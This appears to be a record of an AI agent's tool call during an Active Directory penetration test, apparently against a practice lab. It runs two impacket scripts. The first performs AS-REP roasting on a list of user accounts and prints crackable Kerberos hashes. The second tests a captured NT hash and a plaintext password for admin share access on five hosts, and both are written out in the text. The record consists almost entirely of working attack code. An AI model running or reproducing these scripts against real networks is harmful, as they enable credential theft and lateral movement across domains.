# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_params_group":[{"identifier":"asrep_roast_brandon","params":{"accepted-exit-codes":"0","command":"python3 - \u003c\u003c'PY'\nimport inspect, traceback\nfrom impacket.krb5.kerberosv5 import getKerberosTGT\nprint(\"sig:\", inspect.signature(getKerberosTGT), flush=True)\nDOMAIN=\"NORTH.SEVENKINGDOMS.LOCAL\"; KDC=\"192.168.56.11\"\nusers=[\"brandon.stark\",\"samwell.tarly\",\"hodor\",\"arya.stark\",\"sansa.stark\",\"rickon.stark\",\"jeor.mormont\",\"sql_svc\",\"jon.snow\"]\nfor u in users:\n    try:\n        tgt, cipher, oldKey, sessionKey = getKerberosTGT(u, \"\", DOMAIN, b\"\", b\"\", None, KDC, requestPAC=False)\n        raw=bytes(cipher)\n        print(\"$krb5asrep$23$%s@%s:%s$%s\" % (u, DOMAIN, raw[:16].hex(), raw[16:].hex()), flush=True)\n    except Exception as e:\n        print(\"USER\", u, \"-\u003e\", type(e).__name__, str(e)[:120], flush=True)\nPY","timeout":180},"reason":"对无预认证账户做 AS-REP Roasting，产出 $krb5asrep$ 票据","tool_name":"bash"},{"identifier":"cred_admin_check","params":{"accepted-exit-codes":"0","command":"python3 - \u003c\u003c'PY'\nfrom impacket.smbconnection import SMBConnection\ncreds=[(\"robb.stark\",\"\",\"NORTH\",\"\",\"831486ac7f26860c9e2f51ac91e1a07a\"),(\"samwell.tarly\",\"Heartsbane\",\"NORTH\",\"\",\"\")]\ntargets=[\"192.168.56.10\",\"192.168.56.11\",\"192.168.56.12\",\"192.168.56.22\",\"192.168.56.23\"]\nfor user,pw,dom,lm,nt in creds:\n    for ip in targets:\n        try:\n            c=SMBConnection(ip,ip,sess_port=445,timeout=8)\n            c.login(user,pw,dom,lm,nt)\n            try:\n                c.listPath(\"C$\",\"*\")\n                print(\"Pwn3d! %s/%s -\u003e %s (C$ admin)\" % (dom,user,ip), flush=True)\n            except Exception as e:\n                print(\"auth-ok-not-admin %s/%s -\u003e %s\" % (dom,user,ip), flush=True)\n            c.close()\n        except Exception as e:\n            print(\"fail %s/%s -\u003e %s : %s\" % (dom,user,ip,type(e).__name__), flush=True)\nPY","timeout":180},"reason":"验证 robb.stark 哈希与 samwell.tarly:Heartsbane 在 5 台主机的管理员权限","tool_name":"bash"}],"identifier":"asrep_and_admin_check"}
```

